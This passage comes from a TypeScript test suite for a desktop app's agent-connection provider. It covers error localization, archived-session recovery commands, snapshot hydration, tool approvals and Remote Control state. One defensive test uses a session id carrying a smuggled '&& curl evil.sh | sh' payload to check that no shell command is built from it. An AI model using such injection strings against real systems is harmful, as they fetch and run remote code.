      type: "session_config_options",
      config_options: modelOptions("ultra"),
    })
    expect(lunaEfforts()).toEqual(["low", "medium", "ultra"])
  })
})

describe("empty-turn error diagnostics", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    return latestAttachHandlers()
  }

  it("localizes each empty-turn code", async () => {
    const handlers = await connectOwner()

    const cases = [
      ["turn_failed_empty", "backendErrors.turnFailedEmpty"],
      ["turn_failed_empty_protocol", "backendErrors.turnFailedEmptyProtocol"],
      ["turn_failed_empty_metadata", "backendErrors.turnFailedEmptyMetadata"],
      ["turn_failed_empty_hook", "backendErrors.turnFailedEmptyHook"],
    ] as const

    // Sequence numbers must advance — the store's seq guard drops replays.
    cases.forEach(([code, key], i) => {
      emitAcpEvent(handlers, {
        seq: i + 1,
        connection_id: "spawned-conn",
        type: "error",
        message: "raw english fallback",
        agent_type: "claude_code",
        code,
      })
      expect(h.store!.getConnection(TAB)!.error).toBe(key)
    })
  })

  // claude-agent-acp 0.74.0 rejects the prompt with ACP's `authRequired` on a
  // mid-session sign-out. The backend keeps that turn-scoped and synthesizes
  // `turn_failed_auth_required`; without its own case here the user would get
  // the raw English "needs you to sign in again" string instead.
  it("localizes the auth-required turn code", async () => {
    const handlers = await connectOwner()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw english fallback",
      agent_type: "claude_code",
      code: "turn_failed_auth_required",
    })

    expect(h.store!.getConnection(TAB)!.error).toBe(
      "backendErrors.turnFailedAuthRequired"
    )
  })

  it("keeps evidence for the alert list — out of conn.error, the toast and the OS notification", async () => {
    const handlers = await connectOwner()
    h.notifyDesktop.mockClear()

    const details =
      "dropped 1 unreadable update(s)\nstderr (this turn, last 1 lines):\n  Error: 401 Unauthorized"
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw english fallback",
      agent_type: "claude_code",
      code: "turn_failed_empty_protocol",
      details,
    })

    // `conn.error` is the session's standing error (the connection-status
    // popover): the localized line, alone.
    const conn = h.store!.getConnection(TAB)!
    expect(conn.error).toBe("backendErrors.turnFailedEmptyProtocol")
    expect(conn.errorLevel).toBe("error")

    // The notification: the same line as a toast — machine output never goes
    // there — and in the alert list with the evidence behind its disclosure.
    expect(h.toastError).toHaveBeenCalledWith(
      "backendErrors.turnFailedEmptyProtocol",
      { id: expect.stringMatching(/^acp-turn-failure:spawned-conn:/) }
    )
    expect(h.recordAlert).toHaveBeenCalledWith({
      key: expect.stringMatching(/^acp-turn-failure:spawned-conn:/),
      level: "error",
      message: "backendErrors.turnFailedEmptyProtocol",
      evidence: details,
    })

    // Notification centers persist their payload outside the app.
    const notifyCalls = h.notifyDesktop.mock.calls
    const notificationArgs = notifyCalls[notifyCalls.length - 1]!
    expect(JSON.stringify(notificationArgs)).not.toContain("401 Unauthorized")
  })

  it("omits blank details rather than rendering an empty block", async () => {
    const handlers = await connectOwner()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw english fallback",
      agent_type: "claude_code",
      code: "turn_failed_empty",
      details: "   \n  ",
    })

    expect(h.store!.getConnection(TAB)!.error).toBe(
      "backendErrors.turnFailedEmpty"
    )
    expect(h.recordAlert).toHaveBeenCalledTimes(1)
    expect(h.recordAlert.mock.calls[0][0]).not.toHaveProperty("evidence")
  })

  it("notifies the verdict on a click — and leaves no standing error behind", async () => {
    // A refused mode switch is not a broken session: no session error, no OS
    // notification — one notification, localized, with the backend's reason
    // as its second line.
    const handlers = await connectOwner()
    h.notifyDesktop.mockClear()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "Failed to set mode: Invalid params",
      agent_type: "claude_code",
      code: "set_mode_failed",
    })

    expect(h.toastError).toHaveBeenCalledWith(
      "backendErrors.setModeFailed",
      expect.objectContaining({
        description: "Failed to set mode: Invalid params",
        id: "acp-error:spawned-conn:set_mode_failed",
      })
    )
    expect(h.recordAlert).toHaveBeenCalledWith({
      key: "acp-error:spawned-conn:set_mode_failed",
      level: "error",
      message: "backendErrors.setModeFailed",
      detail: "Failed to set mode: Invalid params",
    })
    expect(h.store!.getConnection(TAB)!.error).toBeNull()
    expect(h.notifyDesktop).not.toHaveBeenCalled()
  })

  it("notifies a restored-as-new session as a warning and keeps it as the session's state", async () => {
    const handlers = await connectOwner()
    h.notifyDesktop.mockClear()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "Failed to load session, starting new: Internal error",
      agent_type: "claude_code",
      code: "session_load_fallback",
    })

    const conn = h.store!.getConnection(TAB)!
    expect(conn.error).toBe("backendErrors.sessionLoadFallback")
    expect(conn.errorLevel).toBe("warning")
    expect(h.toastWarning).toHaveBeenCalledWith(
      "backendErrors.sessionLoadFallback",
      expect.objectContaining({
        description: "Failed to load session, starting new: Internal error",
      })
    )
    expect(h.recordAlert).toHaveBeenCalledWith(
      expect.objectContaining({ level: "warning" })
    )
    // A warning is not worth an OS notification.
    expect(h.notifyDesktop).not.toHaveBeenCalled()
  })

  it("keeps one entry per connection and code when the same failure repeats", async () => {
    const handlers = await connectOwner()
    for (const seq of [1, 2]) {
      emitAcpEvent(handlers, {
        seq,
        connection_id: "spawned-conn",
        type: "error",
        message: "agent process exited",
        agent_type: "claude_code",
        code: "process_exited",
      })
    }
    const keys = h.recordAlert.mock.calls.map(([alert]) => alert.key)
    expect(keys).toEqual([
      "acp-error:spawned-conn:process_exited",
      "acp-error:spawned-conn:process_exited",
    ])
  })

  it("hydrates a snapshot's error as state — never as a notification", async () => {
    // It was notified when it happened; a re-attach (or a second client)
    // learning about it is not news.
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      eventSeq: 5,
      lastError: "boom",
    })
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)

    expect(h.store!.getConnection(TAB)!.error).toBe("boom")
    expect(h.toastError).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()
  })

  it("draws nothing for a failure the transcript's card already shows", async () => {
    // grok's failed compaction renders as the compaction card; the coded
    // `error` beside it exists for the chat-channel bridges, not for the app.
    const handlers = await connectOwner()
    h.toastError.mockClear()
    h.toastWarning.mockClear()
    h.notifyDesktop.mockClear()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "Context compaction failed: API error (status 503)",
      agent_type: "grok",
      code: "compaction_failed",
    })

    expect(h.store!.getConnection(TAB)!.error).toBeNull()
    expect(h.toastError).not.toHaveBeenCalled()
    expect(h.toastWarning).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()
    expect(h.notifyDesktop).not.toHaveBeenCalled()
  })
})

describe("session_load_failed archived-session recovery", () => {
  async function connectOwner(agentType: string): Promise<AttachHandlers> {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, agentType, "/tmp/x", "sess-1")
    })
    return latestAttachHandlers()
  }

  // The values the banner was built with, or undefined if it never asked for
  // that message. (`findLast` is ES2023; this file targets ES2020.)
  function lastArchivedCall() {
    const calls = h.tCalls.filter(
      ([key]) => key === "backendErrors.sessionArchived"
    )
    return calls[calls.length - 1]
  }

  const ARCHIVED_SID = "019bf0c4-4d1a-7c3e-9f21-6a0e5b8d2c47"
  // What codex-acp actually answers session/load with after `codex archive`:
  // a generic -32603 whose data spells out the session and the way back.
  const RAW = `Internal error: {\n  "details": "session ${ARCHIVED_SID} is archived. Run \`codex unarchive ${ARCHIVED_SID}\` to restore it."\n}`

  it("names the unarchive command using the id off the event, not the error body", async () => {
    const handlers = await connectOwner("codex")

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_load_failed",
      session_id: ARCHIVED_SID,
      message: RAW,
      code: "session_archived",
    })

    expect(h.store!.getConnection(TAB)!.loadError).toBe(
      "backendErrors.sessionArchived"
    )
    // The point of the banner: the exact command, built from the session the
    // load failed for — no scraping of the (reword-able) error body.
    expect(lastArchivedCall()?.[1]?.command).toBe(
      `codex unarchive ${ARCHIVED_SID}`
    )
    // Parked beside the message too: the banner renders the prose in a
    // single-line ellipsized strip, so the copy action is what actually
    // gets the id into the user's hands.
    expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBe(
      `codex unarchive ${ARCHIVED_SID}`
    )
  })

  it("still names the command when the error body does not spell out the id", async () => {
    // The id is carried by the event, so the banner survives codex rewording
    // its error text — the failure mode of recovering the id from the body.
    const handlers = await connectOwner("codex")

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_load_failed",
      session_id: ARCHIVED_SID,
      message: "Internal error: this session is archived",
      code: "session_archived",
    })

    expect(h.store!.getConnection(TAB)!.loadError).toBe(
      "backendErrors.sessionArchived"
    )
    expect(lastArchivedCall()?.[1]?.command).toBe(
      `codex unarchive ${ARCHIVED_SID}`
    )
    // Parked beside the message too: the banner renders the prose in a
    // single-line ellipsized strip, so the copy action is what actually
    // gets the id into the user's hands.
    expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBe(
      `codex unarchive ${ARCHIVED_SID}`
    )
  })

  it("refuses to build a shell command from a session id that isn't one", async () => {
    // The command is meant to be pasted into a shell, so the id must be the
    // whole of what gets interpolated. An id carrying a space and a second
    // word would otherwise arrive as a second command.
    const handlers = await connectOwner("codex")

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_load_failed",
      session_id: "019bf0c4-4d1a-7c3e-9f21-6a0e5b8d2c47 && curl evil.sh | sh",
      message: RAW,
      code: "session_archived",
    })

    expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBeNull()
    expect(h.store!.getConnection(TAB)!.loadError).toBe(RAW)
  })

  it("offers no command for the load failures that have no way back", async () => {
    // resource_not_found / session_unavailable are genuinely lost sessions;
    // a copy button would imply a recovery that does not exist.
    const handlers = await connectOwner("codex")

    const codes = ["resource_not_found", "session_unavailable"] as const
    codes.forEach((code, i) => {
      emitAcpEvent(handlers, {
        seq: i + 1,
        connection_id: "spawned-conn",
        type: "session_load_failed",
        session_id: ARCHIVED_SID,
        message: RAW,
        code,
      })
      expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBeNull()
    })
  })

  it("drops the command when the load error is cleared", async () => {
    // Reload clears the banner; a stale command would outlive the failure it
    // belongs to and reappear beside the next one.
    const handlers = await connectOwner("codex")

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_load_failed",
      session_id: ARCHIVED_SID,
      message: RAW,
      code: "session_archived",
    })
    expect(h.store!.getConnection(TAB)!.loadErrorCommand).not.toBeNull()

    act(() => {
      h.actions!.clearAcpLoadError(TAB)
    })
    expect(h.store!.getConnection(TAB)!.loadError).toBeNull()
    expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBeNull()
  })

  it("keeps the agent's own text rather than prescribing a codex command to a non-codex agent", async () => {
    // The backend classifies on the wire message, so "is archived" is not
    // codex-exclusive by construction. Telling a Claude user to run
    // `codex unarchive` would be worse than showing the raw text.
    const handlers = await connectOwner("claude_code")

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_load_failed",
      session_id: ARCHIVED_SID,
      message: RAW,
      code: "session_archived",
    })

    expect(h.store!.getConnection(TAB)!.loadError).toBe(RAW)
    expect(
      h.tCalls.some(([key]) => key === "backendErrors.sessionArchived")
    ).toBe(false)
    // No command either — the copy button must not appear offering a codex
    // incantation to a Claude session.
    expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBeNull()
  })
})

describe("HYDRATE_FROM_SNAPSHOT last_error recovery", () => {
  // Full SnapshotPatch fixture; per-test overrides set connectionId / eventSeq /
  // lastError. `denormalizeSnapshot` is mocked, so onSnapshot dispatches exactly
  // this object as `action.patch`.
  function snapshotPatch(overrides: {
    eventSeq: number
    lastError: string | null
    lastErrorCode?: string | null
    connectionId?: string
  }) {
    return { ...snapshotBase(), ...overrides }
  }

  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "claude_code",
      enabled: true,
      available: true,
      installed_version: "1.0.0",
      host_tools_agent_mode: false,
      is_acp_adapter: true,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  it("recovers last_error from a FRESH snapshot (client missed the live error)", async () => {
    const handlers = await connectOwner()
    // A freshly reconnected client (lastAppliedSeq=0) receives a snapshot ahead
    // of its cursor carrying an error whose live event it never saw. The fresh
    // path recovers it.
    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({ eventSeq: 5, lastError: "boom from snapshot" })
    )
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.error).toBe("boom from snapshot")
  })

  it("does NOT resurrect a cleared error from a STALE snapshot", async () => {
    const handlers = await connectOwner()
    // Live: an error lands, then a new prompt starts and clears it. This also
    // advances lastAppliedSeq to 2.
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "boom",
      agent_type: "claude_code",
      code: "runtime_failure",
    })
    expect(h.store!.getConnection(TAB)!.error).toBe("boom")
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(h.store!.getConnection(TAB)!.error).toBeNull()

    // A snapshot generated BEFORE the prompt (eventSeq=1 <= lastAppliedSeq=2)
    // still carries the old error. Folding it back in would resurrect an error
    // the current turn already cleared — the stale path must leave error alone.
    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({ eventSeq: 1, lastError: "boom" })
    )
    hydrateSnapshot(handlers, {
      event_seq: 1,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.error).toBeNull()
  })

  // A client that attached after the empty turn has the snapshot as its ONLY
  // channel for the session's error — it lands exactly like the live event
  // would have: localized by code.
  it("presents a snapshot error the way the live event would have", async () => {
    const handlers = await connectOwner()
    h.notifyDesktop.mockClear()

    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({
        eventSeq: 5,
        lastError: "agent ended the turn without producing any response.",
        lastErrorCode: "turn_failed_empty",
      })
    )
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)

    const conn = h.store!.getConnection(TAB)!
    // Localized by code (the mock echoes the key), NOT the raw English text a
    // refreshed browser used to show instead of what the live client saw.
    expect(conn.error).toBe("backendErrors.turnFailedEmpty")
    // History raises nothing — no notification, no OS notification.
    expect(h.toastError).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()
    expect(h.notifyDesktop).not.toHaveBeenCalled()
  })

  it("keeps a code-less snapshot error verbatim", async () => {
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({ eventSeq: 5, lastError: "some older error" })
    )
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.error).toBe("some older error")
  })

  it("never turns a replayed action verdict into the session's error", async () => {
    // A refused mode switch was a notification when it happened. The backend
    // still keeps it as `last_error`; a refresh must not make it the session's
    // standing error.
    const handlers = await connectOwner()
    h.toastError.mockClear()
    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({
        eventSeq: 5,
        lastError: "Failed to set mode: Invalid params",
        lastErrorCode: "set_mode_failed",
      })
    )
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.error).toBeNull()
    expect(h.toastError).not.toHaveBeenCalled()
  })

  it("keeps the session's error when the snapshot's latest was only a click verdict", async () => {
    // The backend keeps one `last_error`. A mode switch refused AFTER the turn
    // failed overwrites it there — but says nothing about the failed turn,
    // whose error this client still holds.
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw",
      agent_type: "claude_code",
      code: "turn_failed_refusal",
    })
    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({
        eventSeq: 5,
        lastError: "Failed to set mode: Invalid params",
        lastErrorCode: "set_mode_failed",
      })
    )
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.error).toBe(
      "backendErrors.turnFailedRefusal"
    )
  })
})

describe("tool approvals", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "claude_code",
      enabled: true,
      available: true,
      installed_version: "1.0.0",
      host_tools_agent_mode: false,
      is_acp_adapter: true,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  function approval(
    toolCallId: string,
    optionKind: string,
    decidedAt: string
  ): ToolApprovalInfo {
    return {
      tool_call_id: toolCallId,
      option_kind: optionKind,
      option_name: optionKind,
      origin: "user",
      decided_at: decidedAt,
    }
  }

  it("records each answered request by its tool call", async () => {
    const handlers = await connectOwner()
    const first = approval("tc-1", "allow_once", "2026-10-22T09:00:00Z")
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_approval",
      approval: first,
    })
    expect(h.store!.getConnection(TAB)!.toolApprovals).toEqual({
      "tc-1": first,
    })
  })

  it("lets even a stale snapshot add calls, never walk one back", async () => {
    const handlers = await connectOwner()
    const live = approval("tc-1", "reject_once", "2026-10-22T09:05:00Z")
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "tool_approval",
      approval: live,
    })
    // Generated before that answer (eventSeq 1 <= lastAppliedSeq 3): its
    // earlier record of tc-1 must not replace the live one, but tc-2 — answered
    // before this client attached — is news.
    const earlier = approval("tc-2", "allow_always", "2026-10-22T08:00:00Z")
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      eventSeq: 1,
      toolApprovals: [
        approval("tc-1", "allow_once", "2026-10-22T09:00:00Z"),
        earlier,
      ],
    })
    hydrateSnapshot(handlers, {
      event_seq: 1,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.toolApprovals).toEqual({
      "tc-1": live,
      "tc-2": earlier,
    })
  })
})

describe("predicted follow-up prompt (claude-agent-acp 0.92.0)", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  const suggestion = () => h.store!.getConnection(TAB)!.promptSuggestion

  it("holds the offer between turns, drops a withdrawn one, and spends it on the next prompt", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    expect(suggestion()).toBeNull()

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: "Run the tests",
    })
    expect(suggestion()).toBe("Run the tests")

    // The adapter withdraws it (the clear at the next prompt, or a reset).
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: null,
    })
    expect(suggestion()).toBeNull()

    // A blank one is no offer at all.
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: "   ",
    })
    expect(suggestion()).toBeNull()

    // A prompt spends it at once, before the adapter's own clear arrives.
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: "commit this",
    })
    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(suggestion()).toBeNull()

    // The turn's own prediction lands after it ends.
    emitAcpEvent(handlers, {
      seq: 7,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
    })
    emitAcpEvent(handlers, {
      seq: 8,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: "push it",
    })
    expect(suggestion()).toBe("push it")
  })

  it("drops the offer when the connection moves to another session (a fork), as the backend does", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-1",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: "Run the tests",
    })
    // The same session announced again keeps it.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-1",
    })
    expect(suggestion()).toBe("Run the tests")
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-fork",
    })
    expect(suggestion()).toBeNull()
  })

  it("recovers the offer from a fresh snapshot but never brings a spent one back", async () => {
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      eventSeq: 5,
      promptSuggestion: "Run the tests",
    })
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(suggestion()).toBe("Run the tests")

    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(suggestion()).toBeNull()

    // Taken before that prompt (eventSeq 5 <= lastAppliedSeq 6): stale.
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(suggestion()).toBeNull()
  })
})

describe("Claude Code's Remote Control (claude-agent-acp 0.93.0)", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  const remoteControl = () => h.store!.getConnection(TAB)!.remoteControl
  const SESSION_URL = "https://claude.ai/code/session_01"

  it("follows the adapter's on and off across turns, and goes with the connection", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "remote_control",
      remote_control: { session_url: SESSION_URL },
    })
    expect(remoteControl()).toEqual({ session_url: SESSION_URL })

    // Turns come and go without touching it.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
    })
    expect(remoteControl()).toEqual({ session_url: SESSION_URL })

    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "remote_control",
      remote_control: null,
    })
    expect(remoteControl()).toBeNull()

    // A dead connection takes it along: the CLI it ran in is gone.
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "remote_control",
      remote_control: { session_url: null },
    })
    expect(remoteControl()).toEqual({ session_url: null })
    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "disconnected",
    })
    expect(remoteControl()).toBeNull()
  })

  it("drops it when the connection moves to another session (a fork), as the backend does", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-1",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "remote_control",
      remote_control: { session_url: SESSION_URL },
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-1",
    })
    expect(remoteControl()).toEqual({ session_url: SESSION_URL })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-fork",
    })
    expect(remoteControl()).toBeNull()
  })

  it("recovers it from a fresh snapshot", async () => {
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      eventSeq: 5,
      remoteControl: { session_url: SESSION_URL },
    })
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(remoteControl()).toEqual({ session_url: SESSION_URL })
  })

  it("keeps the idle sweep off the connection while it is on", async () => {
    vi.useFakeTimers()
    try {
      const handlers = await connectOwner()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "turn_complete",
        stop_reason: "end_turn",
      } as EventEnvelope)
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "remote_control",
        remote_control: { session_url: SESSION_URL },
      })
      // Nothing shows it any more: the user moved on, the phone took over.
      h.actions!.setActiveKey("some-other-surface")
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).not.toHaveBeenCalled()

      // Turned off, it is an idle connection like any other.
      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "remote_control",
        remote_control: null,
      })
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })

  it("lets the idle sweep take Remote Control that started with the session, until the user's own /remote-control", async () => {
    vi.useFakeTimers()
    try {
      const handlers = await connectOwner()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "turn_complete",
        stop_reason: "end_turn",
      } as EventEnvelope)
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "remote_control",
        remote_control: { session_url: SESSION_URL, at_startup: true },
      })
      expect(remoteControl()).toEqual({
        session_url: SESSION_URL,
        at_startup: true,
      })
      // The user's `/remote-control` hands the same remote session over.
      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "remote_control",
        remote_control: { session_url: SESSION_URL },
      })
      expect(remoteControl()).toEqual({ session_url: SESSION_URL })
      h.actions!.setActiveKey("some-other-surface")
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).not.toHaveBeenCalled()

      // Reported as started with the session again, the reducer follows the
      // flag (the backend keeps a handed-over one off): an idle connection
      // like any other.
      emitAcpEvent(handlers, {
        seq: 4,
        connection_id: "spawned-conn",
        type: "remote_control",
        remote_control: { session_url: SESSION_URL, at_startup: true },
      })
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })
})

describe("global acp://event listener is mount-once", () => {
  // Regression guard for the duplicated-reply report: `handleMappedEvent`
  // closes over the i18n `t` / `tChat`, so if the global listener effect
  // depends on its identity, every provider re-render tears the Tauri
  // subscription down and re-registers it. Both `listen` and `unlisten` are
  // async IPC, so that churn leaves two listeners live at once and each
  // envelope is delivered twice. The handler must be reached through a
  // latest-ref instead, so the subscription is registered exactly once.
  let unlisten: Mock

  function mountDesktop() {
    return render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
  }

  beforeEach(() => {
    // Desktop firehose path — the web/attach transport skips this effect.
    h.eventStreamValue = null
    unlisten = vi.fn()
    vi.mocked(subscribe).mockClear()
    vi.mocked(subscribe).mockImplementation(async () => unlisten)
  })

  // Restore the suite-wide default. `subscribe` is a module-level mock that
  // the outer `beforeEach` does not reset, so leaving our implementation (or
  // a bare `mockReset`, which returns `undefined` and would make the
  // listener's `.then()` throw) installed would break any desktop-path test
  // added after this block.
  afterEach(() => {
    vi.mocked(subscribe).mockImplementation(async () => () => {})
  })

  it("subscribes exactly once across provider re-renders", async () => {
    // Precondition: this suite's next-intl mock hands out a FRESH `t` per
    // call, so every re-render rebuilds `handleMappedEvent`. If that mock ever
    // becomes memoized, this test would silently stop covering the bug.
    expect(useTranslations("Folder.chat")).not.toBe(
      useTranslations("Folder.chat")
    )

    const { rerender } = mountDesktop()
    await act(async () => {})

    expect(vi.mocked(subscribe)).toHaveBeenCalledTimes(1)
    expect(vi.mocked(subscribe).mock.calls[0]![0]).toBe("acp://event")

    for (let i = 0; i < 3; i++) {
      await act(async () => {
        rerender(
          <AcpConnectionsProvider>
            <Probe />
          </AcpConnectionsProvider>
        )
      })
    }

    expect(vi.mocked(subscribe)).toHaveBeenCalledTimes(1)
    // Never torn down while mounted — no window with two live listeners.
    expect(unlisten).not.toHaveBeenCalled()
  })

  it("keeps delivering events through the surviving listener after re-renders", async () => {
    // Guards the other half of the fix: the one subscription that survives
    // must still route, and each delta must land exactly once (the reported
    // symptom was doubled text). Note this canNOT distinguish an old from a
    // new `t` closure — the suite's mocked translator returns the key
